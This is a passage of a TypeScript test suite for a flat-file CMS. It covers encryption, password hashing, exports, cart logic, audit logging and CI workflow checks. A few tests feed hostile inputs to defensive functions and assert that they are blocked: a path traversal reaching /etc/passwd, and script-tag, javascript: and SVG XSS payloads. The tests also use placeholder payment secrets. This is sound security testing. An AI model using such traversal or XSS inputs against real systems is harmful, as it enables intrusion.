import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import JSZip from 'jszip';
import {
  BruteForceGuard,
  deriveDeterministicPqKeyPair,
  hashPassword,
  pqDecryptJson,
  pqEncryptJson,
  validatePasswordStrength,
  verifyPassword,
} from './crypto';
import { FlatFileCmsStore, safeResolve } from './storage';
import {
  buildStaticSiteZip,
  generateEpubBuffer,
  generateRssXml,
  parseWordPressWxrXml,
} from './exporter';
import {
  computeInboundLinks,
  evaluateFieldCondition,
  getVisibleBlueprintFields,
  slugify,
} from '../src/utils/blueprints';
import { calculateCartSummary } from '../src/utils/store';
import {
  fastSearch,
  markdownToSafeHtml,
  renderBlocksToStaticHtml,
  resolveGallerySlides,
  sanitizeMediaUrl,
} from '../src/utils/content';

test('ML-KEM-768 + AES-256-GCM post-quantum encryption roundtrips compressed JSON and rejects tampering', () => {
  const kp = deriveDeterministicPqKeyPair('test-master-seed-for-verselio-pq-2026');
  const sample = { title: 'Post-Quantum Vault', body: 'A'.repeat(2000), tags: ['pqc', 'flat-file'] };

  const env = pqEncryptJson(sample, kp.publicKey, 'gzip', 6);
  assert.equal(env.v, 'vsl-pq1');
  assert.equal(env.alg, 'ML-KEM-768+AES-256-GCM');
  assert.ok(env.compressedBytes < env.rawBytes, 'Payload should be compressed smaller than raw JSON');

  const decoded = pqDecryptJson<typeof sample>(env, kp.secretKey);
  assert.deepEqual(decoded, sample);

  // Tamper auth tag and assert decryption fails
  const tampered = { ...env, data: Buffer.from('tampered-ciphertext').toString('base64') };
  assert.throws(() => pqDecryptJson(tampered, kp.secretKey));
});

test('scrypt password hashing, password strength, and brute-force lockout guard work accurately', () => {
  const weak = validatePasswordStrength('short', 10, true);
  assert.equal(weak.valid, false);

  const strong = validatePasswordStrength('Verselio#2026!Vault', 10, true);
  assert.equal(strong.valid, true);
  assert.ok(strong.score >= 85);

  const rec = hashPassword('Verselio#2026!Vault');
  assert.equal(verifyPassword('Verselio#2026!Vault', rec), true);
  assert.equal(verifyPassword('WrongPass!123', rec), false);

  const guard = new BruteForceGuard();
  assert.equal(guard.recordFailure('ip:admin', 3, 5).locked, false);
  assert.equal(guard.recordFailure('ip:admin', 3, 5).locked, false);
  const third = guard.recordFailure('ip:admin', 3, 5);
  assert.equal(third.locked, true);
  assert.equal(guard.check('ip:admin').allowed, false);
  guard.recordSuccess('ip:admin');
  assert.equal(guard.check('ip:admin').allowed, true);
});

test('safeResolve blocks path traversal attempts', () => {
  const base = path.resolve(os.tmpdir(), 'verselio-base');
  assert.equal(
    safeResolve(base, 'content', '2026-12', 'post.vsl.pq'),
    path.join(base, 'content', '2026-12', 'post.vsl.pq')
  );
  assert.throws(() => safeResolve(base, '..', 'etc', 'passwd'));
});

test('FlatFileCmsStore enforces global folder separation, monthly folders, and backup rotation', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-test-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();

    assert.ok(fs.existsSync(path.join(tmpDir, 'content')));
    assert.ok(fs.existsSync(path.join(tmpDir, 'themes')));
    assert.ok(fs.existsSync(path.join(tmpDir, 'plugins')));
    assert.ok(fs.existsSync(path.join(tmpDir, 'data')));
    assert.ok(fs.existsSync(path.join(tmpDir, 'config')));
    assert.ok(fs.existsSync(path.join(tmpDir, 'backups')));

    // Verify monthly folders created under content/
    const monthDirs = fs.readdirSync(path.join(tmpDir, 'content'));
    assert.ok(monthDirs.some((m) => /^\d{4}-\d{2}$/.test(m)), 'Monthly YYYY-MM folder must exist');

    // Verify backup count rotation
    cms.updateState((s) => { s.cmsSettings.maxBackups = 2; });
    cms.createBackup('manual');
    cms.createBackup('manual');
    cms.createBackup('manual');
    assert.equal(cms.listBackups().length, 2);

    // Verify ZIP static site export contains Apache, Nginx, Caddy, IIS, RSS, 404, search index
    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);
    assert.ok(zip.file('index.html'));
    assert.ok(zip.file('404.html'));
    assert.ok(zip.file('.htaccess'));
    assert.ok(zip.file('nginx.conf.sample'));
    assert.ok(zip.file('Caddyfile'));
    assert.ok(zip.file('web.config'));
    assert.ok(zip.file('rss.xml'));
    assert.ok(zip.file('sitemap.xml'));
    assert.ok(zip.file('search-index.json'));

    // Verify EPUB export structure
    const epubBuf = await generateEpubBuffer(state);
    const epubZip = await JSZip.loadAsync(epubBuf);
    assert.ok(epubZip.file('mimetype'));
    assert.ok(epubZip.file('OEBPS/content.opf'));

    // Verify RSS XML includes resized hero enclosure dimensions
    const rss = generateRssXml(state);
    assert.ok(rss.includes('media:content'));
    assert.ok(rss.includes(`width="${state.siteSettings.rssImageWidth}"`));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Blueprint conditional logic, backlinks, cart coupons, markdown XSS escaping, and WordPress WXR parser', () => {
  assert.equal(slugify('Hello, Verselio 2026!'), 'hello-verselio-2026');

  assert.equal(
    evaluateFieldCondition({ field: 'article_format', operator: 'equals', value: 'case_study' }, { article_format: 'case_study' }),
    true
  );
  assert.equal(
    evaluateFieldCondition({ field: 'article_format', operator: 'equals', value: 'case_study' }, { article_format: 'essay' }),
    false
  );

  const visible = getVisibleBlueprintFields(
    [
      { id: '1', handle: 'fmt', label: 'Format', type: 'select', instructions: '' },
      { id: '2', handle: 'loc', label: 'Location', type: 'text', instructions: '', condition: { field: 'fmt', operator: 'equals', value: 'case_study' } },
    ],
    { fmt: 'essay' }
  );
  assert.equal(visible.length, 1);

  // Markdown XSS safety
  const html = markdownToSafeHtml('Hello <script>alert(1)</script> [click](javascript:alert(1)) **bold**');
  assert.ok(!html.includes('<script>'));
  assert.ok(!html.includes('javascript:'));
  assert.ok(html.includes('<strong>bold</strong>'));

  // Store cart + coupon math
  const summary = calculateCartSummary(
    [{ productId: 'p1', quantity: 2 }],
    [{ id: 'p1', title: 'Book', slug: 'book', price: 50, currency: 'USD', image: '', description: '', sizes: [], options: [], stock: 5, active: true }],
    [{ id: 'c1', code: 'SAVE15', discountType: 'percent', value: 15, minSubtotal: 40, active: true }],
    'save15'
  );
  assert.equal(summary.subtotal, 100);
  assert.equal(summary.discount, 15);
  assert.equal(summary.total, 85);

  // WordPress WXR import
  const wxr = `<rss><channel><item><title>WP Hello</title><wp:post_type>post</wp:post_type><wp:status>publish</wp:status><wp:post_name>wp-hello</wp:post_name><wp:post_date>2026-10-12 09:00:00</wp:post_date><content:encoded><![CDATA[<p>Body from WP</p>]]></content:encoded><category domain="post_tag"><![CDATA[Migration]]></category></item></channel></rss>`;
  const parsed = parseWordPressWxrXml(wxr, 'auth-1');
  assert.equal(parsed.importedPosts.length, 1);
  assert.equal(parsed.importedPosts[0].monthFolder, '2026-10');
  assert.deepEqual(parsed.importedPosts[0].tags, ['Migration']);

  // Backlink detection & fast search
  const inbound = computeInboundLinks('p2', 'about', 'page', [
    {
      ...parsed.importedPosts[0],
      id: 'p1',
      title: 'Ref Post',
      slug: 'ref-post',
      contentMarkdown: 'Read our [About](/about) page.',
    },
  ], []);
  assert.equal(inbound.length, 1);
  assert.equal(inbound[0].sourceTitle, 'Ref Post');

  const hits = fastSearch('quantum', [
    { id: '1', title: 'Post-Quantum Security', kind: 'post', subtitle: 'Guide', section: 'posts', searchText: 'ml-kem' },
    { id: '2', title: 'Timber House', kind: 'post', subtitle: 'Arch', section: 'posts', searchText: 'wood' },
  ]);
  assert.equal(hits.length, 1);
  assert.equal(hits[0].id, '1');
});

test('FlatFileCmsStore recovers cleanly on vault key mismatch and re-encrypts auth + backups during PQ key rotation', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-pq-recovery-'));
  try {
    const cms1 = new FlatFileCmsStore(tmpDir);
    const oldFp = cms1.getKeyFingerprint();
    cms1.saveAuthRecord({
      claimed: true,
      adminUsername: 'admin',
      passwordHash: hashPassword('Verselio#2026!Vault'),
      claimedAt: new Date().toISOString(),
    });
    const bak = cms1.createBackup('manual');
    cms1.savePaymentSecrets({
      stripeSecretKey: 'sk_test_51VerselioExampleKey9876',
      paypalClientSecret: 'EPaypalExampleSecretToken4321',
      updatedAt: new Date().toISOString(),
    });
    const payStatusBefore = cms1.getPaymentSecretsStatus();
    assert.equal(payStatusBefore.stripeConfigured, true);
    assert.equal(payStatusBefore.stripeSource, 'vault');
    assert.equal(payStatusBefore.stripeHint, 'sk_test_••••9876');
    assert.ok(!payStatusBefore.stripeHint.includes('Verselio'), 'Masked hint must never leak secret body');
    assert.equal(payStatusBefore.paypalConfigured, true);
    assert.equal(payStatusBefore.paypalHint, '••••4321');

    // Rotate PQ keypair and confirm auth, payment secrets, and backups remain readable without auth-tag errors
    const newFp = cms1.rotatePqKeyPair();
    assert.notEqual(newFp, oldFp);
    const authAfterRotate = cms1.getAuthRecord();
    assert.equal(authAfterRotate.claimed, true);
    assert.equal(verifyPassword('Verselio#2026!Vault', authAfterRotate.passwordHash!), true);
    assert.equal(cms1.getPaymentSecrets().stripeSecretKey, 'sk_test_51VerselioExampleKey9876');
    assert.equal(cms1.getPaymentSecrets().paypalClientSecret, 'EPaypalExampleSecretToken4321');
    assert.ok(cms1.listBackups().some((b) => b.id === bak.id));
    const restored = cms1.restoreBackup(bak.id);
    assert.ok(restored.posts.length >= 3);

    // Verify payment secrets are never exposed in CmsStateBundle exports
    assert.ok(!JSON.stringify(cms1.getState()).includes('sk_test_51VerselioExampleKey9876'));
    assert.ok(!JSON.stringify(cms1.getState()).includes('EPaypalExampleSecretToken4321'));

    // Simulate missing/replaced vault key (e.g. Cloud Run pre-warm copy without key file)
    const keyFile = path.join(tmpDir, 'config', 'vault-key.bin');
    fs.unlinkSync(keyFile);

    // Re-opening store must NOT throw "Unsupported state or unable to authenticate data"
    const cms2 = new FlatFileCmsStore(tmpDir);
    assert.ok(cms2.getState().posts.length >= 3);
    assert.equal(cms2.getAuthRecord().claimed, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Multiple galleries persist in PQ storage, resolve selected images in order, and render safely to HTML5', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-galleries-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const initial = cms.getState();
    assert.ok(initial.galleries.length >= 2, 'Seeded state must include starter galleries');

    const now = new Date().toISOString();
    cms.updateState((s) => {
      s.galleries.push({
        id: 'gal-custom-portfolio',
        name: 'Custom Selection Set',
        slug: 'custom-selection-set',
        description: 'Selected images in specific order',
        category: 'Portfolio',
        tags: ['selected', 'curated'],
        columns: 4,
        mediaIds: ['med-book', 'med-arch', 'med-vector-mark'],
        createdAt: now,
        updatedAt: now,
      });
    });

    // Re-open store from disk to verify encrypted persistence
    const cmsReloaded = new FlatFileCmsStore(tmpDir);
    const reloaded = cmsReloaded.getState();
    const saved = reloaded.galleries.find((g) => g.id === 'gal-custom-portfolio');
    assert.ok(saved, 'Custom gallery should persist across store reloads');
    assert.deepEqual(saved.mediaIds, ['med-book', 'med-arch', 'med-vector-mark']);
    assert.equal(saved.columns, 4);

    // Resolve slides in exact selection order
    const resolved = resolveGallerySlides(
      { galleryId: 'gal-custom-portfolio' },
      reloaded.galleries,
      reloaded.media
    );
    assert.equal(resolved.slides.length, 3);
    assert.equal(resolved.columns, 4);
    assert.equal(resolved.galleryName, 'Custom Selection Set');
    assert.equal(resolved.slides[0].alt, 'Cloth-bound minimalist architecture monograph on travertine pedestal');
    assert.equal(resolved.slides[1].alt, 'Concrete and oak timber pavilion in misty pine forest at dawn');

    // Render linked gallery block to static HTML5 with Lightbox attributes
    const html = renderBlocksToStaticHtml(
      [{ id: 'blk-g1', type: 'gallery', data: { galleryId: 'gal-custom-portfolio' } }],
      [],
      reloaded.galleries,
      reloaded.media
    );
    assert.ok(html.includes('data-vsl-lightbox="true"'));
    assert.ok(html.includes('data-columns="4"'));
    assert.ok(html.includes('data-gallery-name="Custom Selection Set"'));
    assert.ok(html.includes('data:image/svg+xml'));

    // Verify sanitizeMediaUrl blocks script-bearing SVG data URIs while allowing clean SVG
    assert.equal(sanitizeMediaUrl('data:image/svg+xml;utf8,<svg><script>alert(1)</script></svg>'), '#');
    assert.equal(sanitizeMediaUrl('javascript:alert(1)'), '#');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Image effects, scroll animator CSS, Theme Designer style presets, and built-in static website search export work end-to-end', async () => {
  const {
    buildImageFilterCss,
    hasActiveImageEffects,
    buildScrollEffectsCss,
    THEME_STYLE_PRESETS,
    IMAGE_EFFECT_PRESETS,
    DEFAULT_SCROLL_EFFECTS,
  } = await import('../src/utils/effects');

  assert.ok(THEME_STYLE_PRESETS.length >= 8, 'Theme Designer should provide at least 8 style presets');
  assert.ok(Object.keys(IMAGE_EFFECT_PRESETS).length >= 9, 'Image Effects Studio should provide at least 9 presets');

  // Image filter CSS generation
  assert.equal(buildImageFilterCss(undefined), 'none');
  assert.equal(hasActiveImageEffects(undefined), false);
  const warmFilmCss = buildImageFilterCss({
    preset: 'warm-film',
    brightness: 105,
    contrast: 120,
    saturate: 115,
    grayscale: 0,
    sepia: 10,
    hueRotate: 0,
    blur: 0,
    vignette: 35,
    hoverEffect: 'zoom',
    frame: 'polaroid',
  });
  assert.ok(warmFilmCss.includes('contrast(120%)'));
  assert.ok(warmFilmCss.includes('sepia(10%)'));
  assert.equal(hasActiveImageEffects({ preset: 'warm-film', hoverEffect: 'zoom' }), true);

  // Scroll animator CSS generation
  const scrollCss = buildScrollEffectsCss({
    ...DEFAULT_SCROLL_EFFECTS,
    enabled: true,
    defaultReveal: 'fade-up',
    durationMs: 700,
    distancePx: 32,
    progressBar: true,
    parallaxEnabled: true,
  });
  assert.ok(scrollCss.includes('[data-vsl-scroll]'));
  assert.ok(scrollCss.includes('prefers-reduced-motion'));
  assert.ok(scrollCss.includes('.vsl-scroll-progress'));
  assert.ok(scrollCss.includes('700ms'));

  // Block renderer emits image effects + scroll attributes
  const renderedHtml = renderBlocksToStaticHtml(
    [
      {
        id: 'blk-img-fx',
        type: 'image',
        data: {
          url: '/media/sample.jpg',
          alt: 'Filtered architecture photo',
          scrollEffect: 'zoom-in',
          imageEffects: {
            preset: 'noir',
            brightness: 100,
            contrast: 130,
            saturate: 100,
            blur: 0,
            sepia: 0,
            grayscale: 100,
            hueRotate: 0,
            vignette: 40,
            hoverEffect: 'ken-burns',
            frame: 'editorial-border',
          },
        },
      },
    ],
    [],
    [],
    []
  );
  assert.ok(renderedHtml.includes('data-vsl-scroll="zoom-in"'));
  assert.ok(renderedHtml.includes('vsl-fx-hover-kenburns'));
  assert.ok(renderedHtml.includes('vsl-fx-frame-editorial'));
  assert.ok(renderedHtml.includes('grayscale(100%)'));
  assert.ok(renderedHtml.includes('box-shadow:inset'));

  // Static ZIP export contains dedicated search.html, runtime site-fx.js, header search bar, and enriched search-index.json
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-search-export-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();
    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);

    const searchHtml = await zip.file('search.html')?.async('string');
    const indexHtml = await zip.file('index.html')?.async('string');
    const siteFxJs = await zip.file('assets/site-fx.js')?.async('string');
    const searchJsonRaw = await zip.file('search-index.json')?.async('string');
    const css = await zip.file('assets/style.css')?.async('string');

    assert.ok(searchHtml && searchHtml.includes('data-vsl-page-search-input'), 'search.html must include live search input');
    assert.ok(indexHtml && indexHtml.includes('data-vsl-search-input'), 'index.html header must include website search box');
    assert.ok(siteFxJs && siteFxJs.includes('IntersectionObserver'), 'site-fx.js must power scroll reveal observer');
    assert.ok(siteFxJs && siteFxJs.includes('search-index.json'), 'site-fx.js must query search-index.json');
    assert.ok(css && css.includes('[data-vsl-scroll]'), 'style.css must contain scroll reveal CSS');

    const searchEntries = JSON.parse(searchJsonRaw || '[]') as Array<{ type: string; title: string }>;
    assert.ok(searchEntries.some((e) => e.type === 'post'), 'search-index.json must index posts');
    assert.ok(searchEntries.some((e) => e.type === 'page'), 'search-index.json must index pages');
    assert.ok(searchEntries.some((e) => e.type === 'store'), 'search-index.json must index store products');
    assert.ok(searchEntries.some((e) => e.type === 'gallery'), 'search-index.json must index galleries');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Custom post publication order and Post Card Designer (3D tilt, directional shadows, separators, star voting, anchor link) export end-to-end', async () => {
  const {
    buildPostCardCss,
    getCardShadowCss,
    POST_CARD_PRESETS,
    sortPostsByOrder,
    DEFAULT_POST_CARD_DESIGN,
  } = await import('../src/utils/postCardDesign');

  assert.ok(POST_CARD_PRESETS.length >= 6, 'Post Card Designer should ship at least 6 presets');

  // Verify directional shadow math
  assert.equal(getCardShadowCss('none', 'bottom-right', 'neutral'), 'none');
  const hardBottomRight = getCardShadowCss('hard-offset', 'bottom-right', 'neutral', '#2563eb', '#0f172a');
  assert.equal(hardBottomRight, '6px 8px 0 0 #0f172a');
  const topLeftDeep = getCardShadowCss('deep', 'top-left', 'accent', '#2563eb', '#0f172a');
  assert.ok(topLeftDeep.startsWith('-17px -22px'), `Expected negative X/Y offset for top-left shadow, got: ${topLeftDeep}`);

  // Verify custom post order sorting + static site ZIP export
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-post-cards-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();

    // Reverse publication order of published posts
    const published = state.posts.filter((p) => p.status === 'published');
    assert.ok(published.length >= 2, 'Seeded state must include at least 2 published posts');
    const reversedIds = [...published].reverse().map((p) => p.id);

    cms.updateState((s) => {
      reversedIds.forEach((id, idx) => {
        const found = s.posts.find((p) => p.id === id);
        if (found) found.order = idx;
      });
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.postCardDesign = {
        ...DEFAULT_POST_CARD_DESIGN,
        preset: 'custom',
        borderRadius: 'square',
        effect3d: 'tilt-deep',
        specularGlare: true,
        shadowDepth: 'hard-offset',
        shadowOrientation: 'bottom-right',
        separatorStyle: 'accent-bar',
        showStarVoting: true,
        showCopyLink: true,
      };
    });

    const updatedState = cms.getState();
    const sorted = sortPostsByOrder(updatedState.posts).filter((p) => p.status === 'published');
    assert.equal(sorted[0].id, reversedIds[0], 'First published post must match custom order #0');
    assert.equal(sorted[1].id, reversedIds[1], 'Second published post must match custom order #1');

    const cardCss = buildPostCardCss(updatedState.themes[0]);
    assert.ok(cardCss.includes('.vsl-post-card'), 'Card CSS must style .vsl-post-card');
    assert.ok(cardCss.includes('border-radius:0px'), 'Square border radius must emit 0px');
    assert.ok(cardCss.includes('.vsl-card-sep-accent-bar'), 'Separator class must be generated');

    const { zipBuffer } = await buildStaticSiteZip(updatedState);
    const zip = await JSZip.loadAsync(zipBuffer);
    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';
    const siteFxJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    // Verify publication order in exported index.html inside .vsl-posts-grid
    const gridHtml = indexHtml.slice(indexHtml.indexOf('vsl-posts-grid'));
    const firstIdx = gridHtml.indexOf(`posts/${sorted[0].slug}.html`);
    const secondIdx = gridHtml.indexOf(`posts/${sorted[1].slug}.html`);
    assert.ok(firstIdx !== -1 && secondIdx !== -1 && firstIdx < secondIdx, 'Exported index.html must respect custom post publication order');

    // Verify card features in HTML, CSS, and JS
    assert.ok(indexHtml.includes('vsl-posts-grid'), 'index.html must render .vsl-posts-grid');
    assert.ok(indexHtml.includes('data-vsl-tilt="tilt-deep"'), 'index.html must include 3D tilt attribute');
    assert.ok(indexHtml.includes('vsl-card-sep-accent-bar'), 'index.html must include chosen picture-to-text separator');
    assert.ok(indexHtml.includes('data-vsl-stars="true"'), 'index.html must render star voting widget');
    assert.ok(indexHtml.includes('data-vsl-copy-link='), 'index.html must render anchor copy-link button');
    assert.ok(styleCss.includes('.vsl-post-card'), 'style.css must contain post card designer rules');
    assert.ok(siteFxJs.includes('[data-vsl-tilt]'), 'site-fx.js must wire 3D tilt interaction');
    assert.ok(siteFxJs.includes('[data-vsl-stars]'), 'site-fx.js must wire star voting');
    assert.ok(siteFxJs.includes('[data-vsl-copy-link]'), 'site-fx.js must wire anchor copy-link');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('API client preserves same-origin proxy credentials and retries transient non-JSON gateway responses', () => {
  const clientSrc = fs.readFileSync(path.resolve(process.cwd(), 'src/api/client.ts'), 'utf8');
  assert.ok(clientSrc.includes("credentials: 'same-origin'"), 'API client must use same-origin credentials for Cloud Run preview proxies');
  assert.ok(!clientSrc.includes("credentials: 'omit'"), 'API client must not strip proxy auth cookies with credentials: omit');
  assert.ok(clientSrc.includes("cache: 'no-store'"), 'API client must disable stale HTTP caching on JSON API requests');
});

test('SystemAuditLog tracks recent server responses, redacts query strings, flags non-JSON responses, and enforces ring-buffer cap', async () => {
  const { SystemAuditLog, classifyHttpStatus, sanitizeAuditPath } = await import('./audit');

  assert.equal(classifyHttpStatus(200), 'ok');
  assert.equal(classifyHttpStatus(302), 'redirect');
  assert.equal(classifyHttpStatus(401), 'client-error');
  assert.equal(classifyHttpStatus(503), 'server-error');
  assert.equal(sanitizeAuditPath('/api/auth/status?token=secret123'), '/api/auth/status');

  const log = new SystemAuditLog(12);
  log.recordResponse({
    method: 'GET',
    path: '/api/auth/status?foo=bar',
    status: 200,
    contentType: 'application/json; charset=utf-8',
    durationMs: 3.4,
    sizeBytes: 230,
  });
  log.recordResponse({
    method: 'POST',
    path: '/api/auth/login',
    status: 502,
    contentType: 'text/html; charset=utf-8',
    durationMs: 14.2,
    sizeBytes: 512,
  });
  log.recordEvent({
    category: 'auth',
    severity: 'warn',
    actor: 'admin',
    action: 'auth.login_failed',
    detail: 'Invalid passphrase attempt.',
  });

  const snap = log.getSnapshot();
  assert.equal(snap.summary.totalResponses, 2);
  assert.equal(snap.summary.okCount, 1);
  assert.equal(snap.summary.errorCount, 1);
  assert.equal(snap.summary.nonJsonCount, 1);
  assert.equal(snap.responses[1].path, '/api/auth/status');
  assert.equal(snap.events.length, 1);

  // Verify cap enforcement
  for (let i = 0; i < 20; i++) {
    log.recordResponse({
      method: 'GET',
      path: `/api/test/${i}`,
      status: 200,
      contentType: 'application/json',
      durationMs: 1,
    });
  }
  assert.equal(log.getSnapshot().responses.length, 12);

  log.clear();
  assert.equal(log.getSnapshot().responses.length, 0);
  assert.equal(log.getSnapshot().events[0].action, 'audit.cleared');
});

test('GitHub Actions cross-platform workflow avoids startup_failure expression traps', () => {
  const wfPath = path.resolve(process.cwd(), '.github', 'workflows', 'verselio-cross-platform.yml');
  const wf = fs.readFileSync(wfPath, 'utf8');
  assert.ok(!wf.includes('\t'), 'Workflow YAML must not contain tab characters');
  assert.ok(
    !/^\s*if:\s*.*secrets\./m.test(wf),
    'Workflow must never reference secrets.* directly inside if: expressions (causes GitHub Actions startup_failure)'
  );
  assert.ok(
    !wf.includes("cache: 'npm'"),
    'Workflow must not require package-lock.json cache when npm lockfile is absent'
  );
  assert.ok(
    !wf.includes('actions/upload-artifact'),
    'Workflow must upload directly to GitHub Releases instead of Actions Artifacts to avoid storage quota failures'
  );
  assert.ok(wf.includes('gh release upload'));
  assert.ok(
    wf.includes('GH_REPO: ${{ github.repository }}'),
    'Workflow must pass GH_REPO so gh release commands work without requiring a local git checkout'
  );
  assert.ok(wf.includes('ubuntu-latest') && wf.includes('macos-latest') && wf.includes('windows-latest'));
  assert.ok(wf.includes('assembleDebug'));
  assert.ok(
    !wf.includes('actions/checkout@v4') &&
      !wf.includes('actions/setup-node@v4') &&
      !wf.includes('actions/setup-java@v4') &&
      !wf.includes('android-actions/setup-android@v3'),
    'Workflow must not use deprecated Node 20 GitHub Action versions'
  );
  assert.ok(
    wf.includes('actions/checkout@v7') &&
      wf.includes('actions/setup-node@v7') &&
      wf.includes('actions/setup-java@v6') &&
      wf.includes('android-actions/setup-android@v4'),
    'Workflow must use Node 24-native GitHub Action majors'
  );
});

test('Store cart operations, Luhn/expiry/payment validation, safe masking, and interactive public store.html export work end-to-end', async () => {
  const {
    addOrIncrementCartItem,
    updateCartItemQuantity,
    validateCardNumberLuhn,
    validateCardExpiry,
    validateCheckoutCustomer,
    validateCheckoutPayment,
    maskPaymentDetail,
  } = await import('../src/utils/store');

  // Cart variant separation & stock capping
  let cart = addOrIncrementCartItem([], { productId: 'p1', size: 'A4', option: 'Signed', quantity: 2 }, 3);
  assert.equal(cart.length, 1);
  assert.equal(cart[0].quantity, 2);

  // Adding a different size respects combined product stock cap (only 1 unit remaining)
  cart = addOrIncrementCartItem(cart, { productId: 'p1', size: 'A3', option: 'Unsigned', quantity: 5 }, 3);
  assert.equal(cart.length, 2);
  assert.equal(cart[1].quantity, 1);

  // Decrementing quantity to 0 removes the line item
  cart = updateCartItemQuantity(cart, 1, -1, 3);
  assert.equal(cart.length, 1);

  // Luhn card check & expiry check
  assert.equal(validateCardNumberLuhn('4242 4242 4242 4242'), true);
  assert.equal(validateCardNumberLuhn('4242 4242 4242 4241'), false);
  assert.equal(validateCardExpiry('12/29', new Date('2026-12-11T00:00:00Z')), true);
  assert.equal(validateCardExpiry('01/25', new Date('2026-12-11T00:00:00Z')), false);

  // Customer & payment form validation reject missing fields
  const custErrs = validateCheckoutCustomer({
    customerName: '',
    customerEmail: 'bad-email',
    shippingAddress: '',
    city: '',
    postalCode: '',
    country: '',
  });
  assert.ok(custErrs.customerName && custErrs.customerEmail && custErrs.shippingAddress);

  const payErrs = validateCheckoutPayment({
    gatewayId: 'stripe',
    cardholderName: '',
    cardNumber: '1234',
    cardExpiry: '00/20',
    cardCvc: '1',
  });
  assert.ok(payErrs.cardholderName && payErrs.cardNumber && payErrs.cardExpiry && payErrs.cardCvc);

  // Masking never exposes full PAN or CVC
  const masked = maskPaymentDetail({
    gatewayId: 'stripe',
    cardholderName: 'Claire Laurent',
    cardNumber: '4242 4242 4242 4242',
    cardExpiry: '12/29',
    cardCvc: '789',
  });
  assert.equal(masked, 'Visa •••• 4242');
  assert.ok(!masked.includes('4242 4242') && !masked.includes('789'));

  // Exported static site store.html + store-data.json include interactive cart & payment checkout
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-store-export-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();
    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);

    const storeHtml = (await zip.file('store.html')?.async('string')) || '';
    const storeJson = (await zip.file('store-data.json')?.async('string')) || '';
    const siteFx = (await zip.file('assets/site-fx.js')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';

    assert.ok(storeHtml.includes('data-vsl-add-to-cart'), 'store.html must render Add to Cart buttons');
    assert.ok(storeHtml.includes('data-vsl-size-btn'), 'store.html must render selectable size chips');
    assert.ok(storeHtml.includes('data-vsl-cart-backdrop'), 'store.html must include Cart Drawer');
    assert.ok(storeHtml.includes('data-vsl-checkout-backdrop'), 'store.html must include Checkout Modal');
    assert.ok(siteFx.includes('/api/store/checkout'), 'site-fx.js must submit checkout to /api/store/checkout');
    assert.ok(styleCss.includes('.vsl-cart-drawer'), 'style.css must style the Cart Drawer');

    const parsedStore = JSON.parse(storeJson) as {
      products: Array<{ id: string }>;
      coupons: Array<{ code: string }>;
      gateways: Array<{ id: string }>;
    };
    assert.ok(parsedStore.products.length >= 1, 'store-data.json must include active products');
    assert.ok(parsedStore.gateways.length >= 1, 'store-data.json must include enabled gateways');
    assert.ok(!storeJson.includes('sk_live_') && !storeJson.includes('sk_test_'), 'store-data.json must never leak secrets');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Android workflow fixes sdkmanager tools error with explicit modern SDK packages', () => {
  const wfPath = path.resolve(process.cwd(), '.github', 'workflows', 'verselio-cross-platform.yml');
  const wf = fs.readFileSync(wfPath, 'utf8');
  assert.ok(wf.includes('android-actions/setup-android@v4'), 'Android job must use setup-android@v4');
  assert.ok(
    wf.includes('platforms;android-35') && wf.includes('build-tools;35.0.0') && wf.includes('platform-tools'),
    'Android job must explicitly specify valid SDK packages instead of legacy tools'
  );
  assert.ok(!/packages:\s*['"]?tools\b/.test(wf), 'Workflow must never request removed legacy tools package');
});

test('Gallery relative asset URLs resolve to bundled images (never broken links) and inline store/search bootstrap + magnifier export cleanly', async () => {
  assert.equal(sanitizeMediaUrl('assets/media/hero.jpg'), 'assets/media/hero.jpg');
  assert.equal(sanitizeMediaUrl('../assets/media/gallery-1.jpg'), '../assets/media/gallery-1.jpg');
  assert.equal(sanitizeMediaUrl('javascript:alert(1)'), '#');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-gallery-fix-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();

    // Ensure all 5 new block plugins exist in store
    const pluginIds = new Set(state.plugins.map((p) => p.id));
    for (const id of ['plg-flex-gallery', 'plg-grid-mosaic', 'plg-timeline', 'plg-osm-map', 'plg-charts']) {
      assert.ok(pluginIds.has(id), `Expected built-in plugin ${id}`);
    }

    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);

    const postHtml = (await zip.file('posts/timber-concrete-morning-mist.html')?.async('string')) || '';
    assert.ok(postHtml.includes('vsl-gallery'), 'Post must include gallery markup');
